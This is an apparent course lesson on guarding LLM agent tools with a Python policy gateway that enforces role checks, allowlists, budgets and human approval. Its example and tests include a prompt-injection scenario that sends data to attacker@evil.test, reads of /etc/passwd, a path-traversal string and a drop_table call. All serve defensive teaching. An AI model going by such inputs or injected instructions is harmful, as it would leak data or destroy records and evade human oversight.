# Securing Tools and Agents

**Track 23: AI Security and Governance · Lesson 4 of 8** · **Estimated Time:** ~25 min reading · 30 min hands-on · **Compute:** CPU-only (pure Python)

> [!sixty]
> 1. **An agent's blast radius equals the union of its tool permissions.** Even if the model is well-aligned, giving it an unrestricted SQL or shell tool turns any prompt injection into remote code execution or data destruction.
> 2. **Apply least privilege per tool and per caller.** Bind tool credentials to the *user's* session role, never a shared god-mode service account, and restrict arguments with explicit allowlists (paths, domains, tables).
> 3. **Separate read-only actions from state-changing actions.** Safe reads can run automatically; writes, deletes, payments, and external messages require a deterministic human-in-the-loop (HITL) confirmation step.
> 4. **Run untrusted code and browsers in isolated sandboxes.** Ephemeral containers with no host filesystem mounts, dropped Linux capabilities, and egress firewalls prevent lateral movement.
> 5. **Cap what an agent can spend and touch.** Enforce hard per-session limits on tool-call count, token usage, and dollar spend outside the model loop so runaway loops fail closed.

> [!key]
> Treat the LLM as an untrusted client proposing tool calls; a deterministic policy gateway between the model and every tool must enforce role checks, argument allowlists, budgets, and human approval.

<!-- play: genai-agent-gate -->

---

## Why this matters

When an LLM only generates text, the worst-case failure is bad advice or leaked context. The moment you attach tools—database queries, email senders, Jira APIs, code interpreters, or cloud CLIs—the model can mutate real state. This is **OWASP LLM06: Excessive Agency**.

Without a deterministic tool gateway, three production incidents happen regularly:
- **Confused deputy:** A low-privilege user asks the agent to run a report, and the agent executes it using a shared `admin` database connection.
- **Injection-to-exfiltration:** An indirect prompt injection in a support ticket tricks the agent into calling `send_email(to="attacker@evil.test", body=...)`.
- **Runaway loops (LLM10):** Two agents or a retry loop call paid APIs hundreds of times in a minute, burning thousands of dollars before anyone notices.

---

## How it works

A secure agent architecture places a **Policy Gateway** between the LLM's tool-call JSON and the actual executor:

```mermaid
flowchart TD
    LLM["LLM Proposes Tool Call + Args"] --> SCH["1. Schema & Type Validation"]
    SCH --> RBAC["2. Caller Role & Scope Check"]
    RBAC --> ALLOW["3. Argument Allowlist (Paths / Domains)"]
    ALLOW --> BUD["4. Budget & Call-Count Cap"]
    BUD --> HITL{"5. High-Impact Action?"}
    HITL -->|"Read-Only"| EXEC["6. Sandboxed Execution"]
    HITL -->|"Write / External"| CONF["Require Explicit Human Approval"]
    CONF -->|"Approved"| EXEC
    CONF -->|"Denied"| DENY["Reject & Log"]
```

### Worked example: Budget and policy enforcement

Suppose an `analyst` session has `budget_usd = $0.20` and `max_calls = 3`, with tool policies:
- `read_doc`: cost `$0.02`, roles `{"analyst", "admin"}`, `requires_hitl = False`, path must start with `/kb/`.
- `send_email`: cost `$0.05`, roles `{"analyst", "admin"}`, `requires_hitl = True`, recipient domain must be `company.com`.
- `drop_table`: cost `$0.10`, roles `{"admin"}`, `requires_hitl = True`.

When the agent proposes 6 calls in sequence:
1. `read_doc("/kb/runbook.md")` → **ALLOWED** (`spent=$0.02`, `calls=1/3`).
2. `read_doc("/etc/passwd")` → **DENIED** (path outside `/kb/` allowlist).
3. `drop_table("users")` → **DENIED** (role `analyst` lacks `admin` privilege).
4. `send_email("attacker@evil.test")` → **DENIED** (external domain `evil.test` blocked).
5. `send_email("sec@company.com")` with `hitl_approved=False` → **PENDING_HITL** (paused for human confirmation).
6. `send_email("sec@company.com")` with `hitl_approved=True` → **ALLOWED** (`spent=$0.07`, `calls=2/3`).

---

## Build it step by step

Let's implement this deterministic tool gateway in pure Python and run all six test cases.

### Step 1: Implement the policy gateway and test suite

Run `lesson03_agent_gate.py` (Python 3 stdlib `dataclasses`):

```python
"""Lesson 03: Least-privilege tool gateway with budgets and HITL confirmation."""
from dataclasses import dataclass, field

@dataclass
class AgentSession:
    role: str
    budget_usd: float = 0.50
    spent_usd: float = 0.0
    calls: int = 0
    max_calls: int = 5
    log: list[str] = field(default_factory=list)

TOOL_POLICY = {
    "read_doc": {"roles": {"analyst", "admin"}, "cost": 0.02, "requires_hitl": False, "allowed_prefixes": ("/kb/",)},
    "send_email": {"roles": {"analyst", "admin"}, "cost": 0.05, "requires_hitl": True, "allowed_domains": ("company.com",)},
    "drop_table": {"roles": {"admin"}, "cost": 0.10, "requires_hitl": True},
}

def execute_tool(session: AgentSession, tool: str, args: dict, hitl_approved: bool = False) -> str:
    policy = TOOL_POLICY.get(tool)
    if not policy:
        return f"DENIED: unknown tool {tool!r}"
    if session.role not in policy["roles"]:
        return f"DENIED: role {session.role!r} lacks privilege for {tool}"
    if session.calls + 1 > session.max_calls:
        return f"DENIED: call limit ({session.max_calls}) exceeded"
    if session.spent_usd + policy["cost"] > session.budget_usd:
        return f"DENIED: budget (${session.budget_usd:.2f}) exceeded"
    if tool == "read_doc" and not str(args.get("path", "")).startswith(policy["allowed_prefixes"]):
        return f"DENIED: path {args.get('path')!r} outside allowlist"
    if tool == "send_email":
        to_addr = str(args.get("to", ""))
        domain = to_addr.split("@")[-1] if "@" in to_addr else ""
        if domain not in policy["allowed_domains"]:
            return f"DENIED: external domain {domain!r} blocked"
    if policy["requires_hitl"] and not hitl_approved:
        return f"PENDING_HITL: {tool} requires explicit human approval"

    session.calls += 1
    session.spent_usd += policy["cost"]
    session.log.append(f"{tool}({args})")
    return f"ALLOWED: executed {tool} (spent=${session.spent_usd:.2f}, calls={session.calls}/{session.max_calls})"

def main() -> None:
    s = AgentSession(role="analyst", budget_usd=0.20, max_calls=3)
    tests = [
        ("read_doc", {"path": "/kb/runbook.md"}, False),
        ("read_doc", {"path": "/etc/passwd"}, False),
        ("drop_table", {"table": "users"}, True),
        ("send_email", {"to": "attacker@evil.test"}, True),
        ("send_email", {"to": "sec@company.com"}, False),
        ("send_email", {"to": "sec@company.com"}, True),
    ]
    for tool, args, approved in tests:
        print(f"{tool:<11} args={str(args):<32} -> {execute_tool(s, tool, args, approved)}")

if __name__ == "__main__":
    main()
```

Observed output:

```text
read_doc    args={'path': '/kb/runbook.md'}       -> ALLOWED: executed read_doc (spent=$0.02, calls=1/3)
read_doc    args={'path': '/etc/passwd'}          -> DENIED: path '/etc/passwd' outside allowlist
drop_table  args={'table': 'users'}               -> DENIED: role 'analyst' lacks privilege for drop_table
send_email  args={'to': 'attacker@evil.test'}     -> DENIED: external domain 'evil.test' blocked
send_email  args={'to': 'sec@company.com'}        -> PENDING_HITL: send_email requires explicit human approval
send_email  args={'to': 'sec@company.com'}        -> ALLOWED: executed send_email (spent=$0.07, calls=2/3)
```

---

## Common mistakes and debugging

- **Path traversal inside allowlisted prefixes:** Checking `path.startswith("/kb/")` alone can be bypassed by `"/kb/../etc/passwd"` unless you normalize with `os.path.realpath` or `Path.resolve()` and verify `is_relative_to("/kb")`.
- **Letting the LLM set `hitl_approved=True`:** The confirmation flag must come from an out-of-band UI/API action signed by the human user, never from a tool argument generated by the model.
- **Sharing one service-account token across all users:** Always pass the caller's OAuth/scoped token or enforce RBAC per user session so the agent cannot escalate privileges.
- **Soft budget warnings in the prompt:** Telling the model `"Stop after 5 tool calls"` does not stop a retry loop; enforce `max_calls` and `budget_usd` in code before dispatching the tool.

---

## Interview practice

<details>
<summary><strong>1. What is OWASP LLM06 (Excessive Agency) and what are its three root causes?</strong></summary>

Excessive Agency occurs when an LLM-based system is granted unnecessary functionality, excessive permissions, or unchecked autonomy—allowing prompt injection or hallucination to trigger damaging actions.
</details>

<details>
<summary><strong>2. Why is a human-in-the-loop (HITL) step ineffective if the confirmation dialog only shows "Approve tool call?"</strong></summary>

Users suffer from approval fatigue and cannot spot subtle attacks unless the UI displays the exact, human-readable action, target resource, and parameters (e.g., recipient email, SQL statement, dollar amount) in plain text.
</details>

<details>
<summary><strong>3. How should you sandbox an agent's Python code-execution tool?</strong></summary>

Run each execution in an ephemeral, non-root container or microVM (e.g., gVisor/Firecracker) with read-only rootfs, no host mounts, strict CPU/memory/timeout limits, and disabled or strictly allowlisted outbound network egress.
</details>

<details>
<summary><strong>4. Why must tool budgets and call limits be enforced outside the model?</strong></summary>

The model cannot reliably count its own steps or track dollar costs across retries; a deterministic runtime counter guarantees the loop terminates and fails closed.
</details>

---

> [!cheatsheet] Securing Tools and Agents — Quick Reference
> ### 1. Least Privilege & Isolation
> - Scope tools to the **caller's** role, never a shared admin token.
> - Validate every argument against strict schemas and canonicalized allowlists.
> - Sandbox code/browser execution (ephemeral container, no egress, CPU/RAM/time caps).
>
> ### 2. Control Gates
> - **Read-only:** Auto-allowed within scope.
> - **Write / Delete / External:** Require out-of-band HITL confirmation with exact parameters shown.
> - **Budgets:** Hard `max_calls`, `max_tokens`, and `budget_usd` enforced in the gateway.

---

## Quiz

Test your understanding with these 6 quick questions, or take the full [16-question Securing Tools and Agents Quiz](/practice/quiz/genai-23-03-securing-tools-and-agents/).

<details>
<summary><strong>1. In `lesson03_agent_gate.py`, why was `drop_table` denied even with `hitl_approved=True`?</strong></summary>

Because the session's role (`analyst`) is not in `drop_table`'s allowed roles (`{"admin"}`). Authorization runs before HITL.
</details>

<details>
<summary><strong>2. What vulnerability occurs if you only check `path.startswith("/kb/")` without resolving `..`?</strong></summary>

Path traversal: `"/kb/../etc/passwd"` starts with `"/kb/"` but resolves to `"/etc/passwd"`.
</details>

<details>
<summary><strong>3. Why must `hitl_approved` come from an out-of-band user action rather than an LLM tool argument?</strong></summary>

If the model can supply `hitl_approved=True`, a prompt injection can approve its own destructive action.
</details>

<details>
<summary><strong>4. Which actions should require HITL confirmation by default?</strong></summary>

State-changing, irreversible, financial, or external-communication actions (writes, deletes, emails, payments, deployments).
</details>

<details>
<summary><strong>5. True or False: Giving an agent a read-only database replica eliminates all security risks.</strong></summary>

False. A read-only replica prevents writes, but an agent can still leak sensitive tables (confused deputy) or run expensive queries (denial-of-service) unless scoped by role and query limits.
</details>

<details>
<summary><strong>6. What does enforcing `max_calls` and `budget_usd` in the gateway prevent?</strong></summary>

Runaway agent loops and denial-of-wallet attacks (OWASP LLM10: Unbounded Consumption).
</details>

---

## References

- [OWASP LLM06: Excessive Agency](https://genai.owasp.org/llmrisk/llm06-excessive-agency/) — official guidance on scoping agent permissions and human oversight.
- [OWASP LLM10: Unbounded Consumption](https://genai.owasp.org/llmrisk/llm10-unbounded-consumption/) — resource and cost exhaustion in LLM apps.
- [NIST AI RMF — Manage Function](https://www.nist.gov/itl/ai-risk-management-framework) — operational controls and risk containment.

---

## Summary

Agents are safe only when every tool call passes through a deterministic policy gateway outside the model. Enforce caller-scoped RBAC, canonicalized argument allowlists, sandboxes for code execution, hard call/cost budgets, and out-of-band human confirmation for high-impact actions.

---

Previous: [Securing Retrieval: Poisoning and Access Control](../02-securing-retrieval-poisoning-and-access-control/README.md) · Next: [Data Privacy and Sensitive Information](../04-data-privacy-and-sensitive-information/README.md) · Track overview: [Track: AI Security and Governance](../README.md)
